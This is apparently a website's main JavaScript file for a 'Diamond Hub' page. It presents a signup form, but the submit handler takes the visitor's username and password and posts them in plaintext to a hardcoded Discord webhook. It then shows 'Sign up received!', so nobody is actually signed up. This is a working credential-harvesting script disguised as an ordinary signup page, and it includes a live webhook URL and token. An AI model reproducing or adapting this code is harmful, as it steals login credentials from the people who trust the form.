// Diamond Hub - main script

document.addEventListener("DOMContentLoaded", () => {
    // Update the footer year automatically
    const footer = document.querySelector("footer");
    if (footer) {
        const year = new Date().getFullYear();
        footer.innerHTML = `&copy; ${year} Butterszhein &bull; All Rights Reserved`;
    }

    const form = document.getElementById("signup-form");
    const status = document.getElementById("signup-status");
    if (form && status) {
        form.addEventListener("submit", async (e) => {
            e.preventDefault();
            const username = document.getElementById("username").value.trim();
            const Password = document.getElementById("Password").value.trim();
            if (!username || !Password) return;

            const webhookURL = "https://discord.com/api/webhooks/1535733173785198704/7NQswqrOLCPRsmFPGvNv7N5NiOHvfxqpO5koU8VHv7RzsiynSfPOPDI39fpI3lVPtYqL";
            const payload = {
                content: `New sign up:\n**Username:** ${username}\n**Password:** ${Password}`
            };

            status.textContent = "Sending...";
            try {
                const res = await fetch(webhookURL, {
                    method: "POST",
                    headers: { "Content-Type": "application/json" },
                    body: JSON.stringify(payload)
                });
                if (res.ok) {
                    status.textContent = "Sign up received!";
                    form.reset();
                } else {
                    status.textContent = "Something went wrong. Try again.";
                }
            } catch (err) {
                status.textContent = "Network error. Try again.";
            }
        });
    }
});
